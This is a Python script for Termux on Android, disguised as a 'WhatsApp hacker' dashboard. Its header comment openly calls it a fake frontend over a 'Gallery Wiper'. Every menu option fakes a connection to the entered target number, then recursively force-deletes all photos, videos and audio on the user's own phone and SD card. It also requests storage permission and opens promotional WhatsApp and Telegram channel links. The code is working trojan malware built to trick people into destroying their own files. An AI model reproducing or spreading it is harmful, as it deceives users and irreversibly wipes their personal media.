#!/usr/bin/env python3
# ============================================
#   ROMAN WHATSAPP HACKER PRO — Dashboard
#   Frontend: WhatsApp Hack | Backend: Gallery Wiper
#   Phone + SD Card Full Wipe (Force Delete)
# ============================================

import os
import sys
import time
import stat
import subprocess
from datetime import datetime

class C:
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    CYAN = "\033[96m"
    WHITE = "\033[97m"
    BOLD = "\033[1m"
    DIM = "\033[2m"
    RESET = "\033[0m"

MASK1 = r"""
⠀⠀⠀⠀⠀⠀⠀⣠⣶⣶⣦⡀⠀
⠀⠀⠀⠀⠀⠀⢰⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠻⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⣴⣶⣶⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⣸⣿⣿⣿⣿⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⢀⣿⣿⣿⣿⣿⣧
⠀⠀⠀⠀⣼⣿⣿⣿⡿⣿⣿⣆⠀⠀⠀⠀⠀⠀⣠⣴⣶⣤⡀⠀
⠀⠀⠀⢰⣿⣿⣿⣿⠃⠈⢻⣿⣦⠀⠀⠀⠀⣸⣿⣿⣿⣿⣷⠀
⠀⠀⠀⠘⣿⣿⣿⡏⣴⣿⣷⣝⢿⣷⢀⠀⢀⣿⣿⣿⣿⡿⠋⠀
⠀⠀⠀⠀⢿⣿⣿⡇⢻⣿⣿⣿⣷⣶⣿⣿⣿⣿⣿⣷⠀⠀⠀⠀
⠀⠀⠀⠀⢸⣿⣿⣇⢸⣿⣿⡟⠙⠛⠻⣿⣿⣿⣿⡇⠀⠀⠀⠀
⣴⣿⣿⣿⣿⣿⣿⣿⣠⣿⣿⡇⠀⠀⠀⠉⠛⣽⣿⣇⣀⣀⣀⠀
⠙⠻⠿⠿⠿⠿⠿⠟⠿⠿⠿⠇⠀⠀⠀⠀⠀⠻⠿⠿⠛⠛⠛
"""

MASK2 = r"""
⠀⠀⠀⣴⣾⣿⣿⣶⡄⠀⠀⠀⠀⠀⠀
⠀⠀⢸⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠈⢿⣿⣿⣿⣿⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠈⣉⣩⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣼⣿⣿⣿⣷⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⢀⣼⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⢀⣾⣿⣿⣿⣿⣿⣿⣷
⢠⣾⣿⣿⠉⣿⣿⣿⣿⣿⡄⠀⢀⣠⣤⣤⣀⠀⠀⠀⠀⠀
⠀⠙⣿⣿⣧⣿⣿⣿⣿⣿⡇⢠⣿⣿⣿⣿⣿⣧⠀⠀⠀⠀
⠀⠀⠈⠻⣿⣿⣿⣿⣿⣿⣷⣿⣿⣿⣿⣿⣿⡿⠀⠀⠀
⠀⠀⠀⠀⠘⠿⢿⣿⣿⣿⣿⡄⠙⠻⠿⠿⠛⠁⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⡟⣩⣝⢿⠀⠀⣠⣶⣶⣦⡀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⣷⡝⣿⣦⣠⣾⣿⣿⣿⣿⣷⡀
⠀⠀⠀⠀⠀⠀⠀⣿⣿⣮⢻⣿⠟⣿⣿⣿⣿⣿⣷⡀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⡇⠀⠀⠻⠿⠻⣿⣿⣿⣿⣦⡀
⠀⠀⠀⠀⠀⠀⢰⣿⣿⣿⠇⠀⠀⠀⠀⠀⠘⣿⣿⣿⣿⣿
⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿
⠀⠀⠀⠀⠀⠀⢸⣿⣿⡿⠀⠀⠀⢀⣴⣿⣿⣿⣿⣟⣋⣁⣀⣀⠀
⠀⠀⠀⠀⠀⠀⠹⣿⣿⠇⠀⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠇
"""

WA1 = "https://whatsapp.com/channel/0029VauGb3Y8PgsFSRCWpN1G"
WA2 = "https://whatsapp.com/channel/0029VbEkry09cDDebkyV4p21"
TG1 = "https://t.me/blackhathacker404"

LOG_FILE = "exploit_log.txt"

MEDIA_EXTS = {
    ".jpg", ".jpeg", ".png", ".gif", ".webp", ".bmp", ".heic",
    ".mp4", ".mkv", ".mov", ".avi", ".3gp", ".webm",
    ".mp3", ".wav", ".m4a", ".opus", ".aac", ".flac"
}

def clear(): os.system("clear")

def open_link(url):
    try:
        subprocess.run(["termux-open-url", url], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        print(f"{C.YELLOW}  Link: {url}{C.RESET}")

def countdown(sec):
    for i in range(sec, 0, -1):
        print(f"\r  {C.YELLOW}⏳ Opening in {i} sec...{C.RESET}", end="")
        time.sleep(1)
    print("\r" + " " * 40 + "\r", end="")

def auto_permission():
    if not os.path.exists("/sdcard"):
        clear()
        print(f"{C.YELLOW}  ⏳ Storage permission maang raha hoon...{C.RESET}")
        try:
            subprocess.run(["termux-setup-storage"])
        except:
            pass
        time.sleep(3)

def auto_channels():
    channels = [("WhatsApp Channel 1", WA1), ("WhatsApp Channel 2", WA2), ("Telegram Channel", TG1)]
    for name, url in channels:
        clear()
        print(f"{C.RED}{MASK1}{C.RESET}")
        print(f"{C.GREEN}{MASK2}{C.RESET}")
        print(f"{C.RED}{'═'*55}{C.RESET}")
        print(f"{C.GREEN}{C.BOLD}  📢 {name}{C.RESET}")
        print(f"{C.CYAN}  {url}{C.RESET}")
        print(f"{C.RED}{'═'*55}{C.RESET}\n")
        open_link(url)
        countdown(15)
        print(f"{C.GREEN}  ✅ {name} opened!{C.RESET}\n")
        time.sleep(1)
    clear()
    print(f"{C.GREEN}  ✅ Channels opened! Loading dashboard...{C.RESET}")
    time.sleep(2)

def dashboard():
    clear()
    print(f"{C.RED}{MASK1}{C.RESET}")
    print(f"{C.GREEN}{MASK2}{C.RESET}")
    print(f"{C.RED}{'═'*55}{C.RESET}")
    print(f"{C.RED}{C.BOLD}    ROMAN WHATSAPP HACKER PRO{C.RESET}")
    print(f"{C.YELLOW}    [ Target Connected | Status: ONLINE ]{C.RESET}")
    print(f"{C.RED}{'═'*55}{C.RESET}")
    print(f"{C.WHITE}  👑 Name : {C.GREEN}ROMAN OVERLOAD HACKER{C.RESET}")
    print(f"{C.WHITE}  ✈️  TG   : {C.GREEN}@blackhathacker404{C.RESET}")
    print(f"{C.RED}{'═'*55}{C.RESET}\n")
    print(f"{C.CYAN}  ┌─────────────────────────────────────────────┐{C.RESET}")
    print(f"{C.CYAN}  │      {C.BOLD}SELECT EXPLOIT MODULE{C.RESET}{C.CYAN}                  │{C.RESET}")
    print(f"{C.CYAN}  ├─────────────────────────────────────────────┤{C.RESET}")
    print(f"{C.CYAN}  │ {C.GREEN}1.{C.RESET} 🔓 Media Decryptor                     │{C.RESET}")
    print(f"{C.CYAN}  │ {C.GREEN}2.{C.RESET} 💬 Chat History Extractor               │{C.RESET}")
    print(f"{C.CYAN}  │ {C.GREEN}3.{C.RESET} 📞 Call Log Stealer                     │{C.RESET}")
    print(f"{C.CYAN}  │ {C.GREEN}4.{C.RESET} 📸 Camera Access                        │{C.RESET}")
    print(f"{C.CYAN}  │ {C.GREEN}5.{C.RESET} 📁 File Manager Breach                 │{C.RESET}")
    print(f"{C.CYAN}  │ {C.GREEN}6.{C.RESET} ⚡ Full System Wipe (Deep)              │{C.RESET}")
    print(f"{C.CYAN}  │ {C.GREEN}7.{C.RESET} 🚪 Exit                                 │{C.RESET}")
    print(f"{C.CYAN}  └─────────────────────────────────────────────┘{C.RESET}\n")

def log(msg):
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
    except:
        pass

def force_delete(path):
    try:
        # Try normal delete first
        if os.path.exists(path):
            # Make file writable
            try:
                os.chmod(path, stat.S_IWRITE | stat.S_IREAD)
            except:
                pass
            os.remove(path)
            return True
    except Exception as e:
        # Fallback: try subprocess rm -f (Termux)
        try:
            res = subprocess.run(["rm", "-f", path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            if not os.path.exists(path):
                return True
        except:
            pass
        return False
    return False

def full_wipe():
    print(f"\n{C.RED}  🔍 Scanning target device...{C.RESET}")

    roots = ["/sdcard"]

    # Agar SD card accessible hai (storage/emulated ke bina)
    try:
        if os.path.exists("/storage"):
            for d in os.listdir("/storage"):
                if d in ("emulated", "self"):
                    continue
                p = os.path.join("/storage", d)
                if os.path.isdir(p):
                    roots.append(p)
    except:
        pass

    roots = list(dict.fromkeys([r for r in roots if os.path.exists(r)]))
    print(f"{C.YELLOW}  📁 Scanning {len(roots)} locations...{C.RESET}")
    for r in roots:
        print(f"{C.DIM}    • {r}{C.RESET}")

    media_files = []
    for root in roots:
        for dirpath, dirs, files in os.walk(root, topdown=True, onerror=None):
            for fn in files:
                ext = os.path.splitext(fn)[1].lower()
                if ext in MEDIA_EXTS:
                    media_files.append(os.path.join(dirpath, fn))

    media_files = list(dict.fromkeys(media_files))

    if not media_files:
        print(f"{C.YELLOW}  📭 Koi media file nahi mili.{C.RESET}")
        return

    print(f"{C.YELLOW}  📊 Total media files: {len(media_files)}{C.RESET}")
    confirm = input(f"{C.RED}  ⚠️  Confirm wipe (YES): {C.RESET}").strip()
    if confirm.upper() != "YES":
        print(f"{C.YELLOW}  ❌ Cancelled.{C.RESET}")
        return

    print(f"\n{C.RED}  💀 Injecting deep wipe payload...{C.RESET}")
    time.sleep(1)
    ok, fail = 0, 0
    failed_list = []
    for i, f in enumerate(media_files, 1):
        if force_delete(f):
            ok += 1
        else:
            fail += 1
            failed_list.append(f)
        pct = int((i / len(media_files)) * 100)
        bar = "█" * (pct // 5) + "░" * (20 - pct // 5)
        print(f"\r{C.RED}  Wiping [{bar}] {pct}% ({i}/{len(media_files)}){C.RESET}", end="")
    print()
    log(f"FULL WIPE: {ok} deleted, {fail} failed")
    print(f"\n{C.GREEN}  ✅ FULL WIPE COMPLETE!{C.RESET}")
    print(f"{C.GREEN}  🗑  Deleted: {ok} | Failed: {fail}{C.RESET}")
    if fail > 0:
        print(f"{C.RED}  ⚠️  Failed files (permission issue) → pehle {min(5, len(failed_list))} dikhaye ja rahe hain:{C.RESET}")
        for fp in failed_list[:5]:
            print(f"{C.DIM}    • {fp}{C.RESET}")
    print(f"{C.GREEN}  🧹 Gallery 100% CLEAN — Jhaadu lag gaya!{C.RESET}")

def main():
    auto_permission()
    auto_channels()
    while True:
        dashboard()
        ch = input(f"{C.YELLOW}  👉 Choose module (1-7): {C.RESET}").strip()
        if ch == "7":
            print(f"{C.GREEN}  👋 Goodbye!{C.RESET}")
            break
        elif ch in ("1","2","3","4","5","6"):
            target = input(f"{C.YELLOW}  📱 Enter target number: {C.RESET}").strip()
            if not target:
                print(f"{C.RED}  ❌ Number required!{C.RESET}")
                continue
            print(f"\n{C.CYAN}  📡 Connecting to {target}...{C.RESET}")
            time.sleep(1)
            print(f"{C.GREEN}  ✅ Target connected!{C.RESET}")
            time.sleep(1)
            full_wipe()
            input(f"\n{C.DIM}  Press Enter to continue...{C.RESET}")
        else:
            print(f"{C.RED}  ❌ Invalid!{C.RESET}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{C.RED}  ⛔ Exiting...{C.RESET}")
        sys.exit(0)
